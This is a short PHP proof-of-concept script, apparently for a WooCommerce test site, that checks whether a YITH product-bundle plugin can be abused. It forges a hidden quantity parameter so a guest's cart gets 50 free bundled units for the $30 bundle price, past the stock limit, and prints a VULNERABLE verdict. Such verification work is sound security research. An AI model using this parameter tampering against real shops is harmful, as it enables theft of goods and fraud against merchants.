<?php
if ( ! function_exists('wc_get_product') ) { echo "WC not loaded\n"; return; }
$bundle_id = (int) get_option('rt_yith_bundle');
$widget_id = (int) get_option('rt_yith_widget');

if ( is_null(WC()->cart) ) { wc_load_cart(); }
WC()->cart->empty_cart();

// ---- ATTACK: simulate the guest request with the hidden tamper param ----
$TAMPER = 50;
$_REQUEST['yith_bundle_quantity_1'] = $TAMPER;   // absint, no upper bound, not offered in UI
$_POST['yith_bundle_quantity_1']    = $TAMPER;
$_GET['yith_bundle_quantity_1']     = $TAMPER;

$key = WC()->cart->add_to_cart($bundle_id, 1);
echo "added bundle, cart_key=".($key?:'FAIL')."\n";

$widget_qty_in_cart = 0; $bundle_price = null; $widget_line = null;
foreach ( WC()->cart->get_cart() as $ci ) {
    $pid = $ci['product_id'];
    $qty = $ci['quantity'];
    $line = $ci['line_subtotal'];
    $name = get_the_title($pid);
    echo "  cart: product_id=$pid name=\"$name\" qty=$qty line_subtotal=$line\n";
    if ($pid == $widget_id) { $widget_qty_in_cart = $qty; $widget_line = $line; }
    if ($pid == $bundle_id) { $bundle_price = $line; }
}
$total = WC()->cart->get_cart_contents_total();
echo "cart_total=$total\n";
echo "widget default qty in bundle = 1; requested tamper = $TAMPER\n";
$stock = wc_get_product($widget_id)->get_stock_quantity();
echo "VERDICT: widget_qty_in_cart=$widget_qty_in_cart (expected 1 if safe, $TAMPER if tampered), widget_line_subtotal=$widget_line (0 = free), widget_stock=$stock\n";
if ($widget_qty_in_cart == $TAMPER && $widget_line == 0 && $total == 30) {
    echo "RESULT: VULNERABLE - guest set bundled qty to $TAMPER free units, paying only the \$30 bundle price; stock ceiling ($stock) bypassed.\n";
} else {
    echo "RESULT: not reproduced (qty=$widget_qty_in_cart line=$widget_line total=$total)\n";
}
WC()->cart->empty_cart();
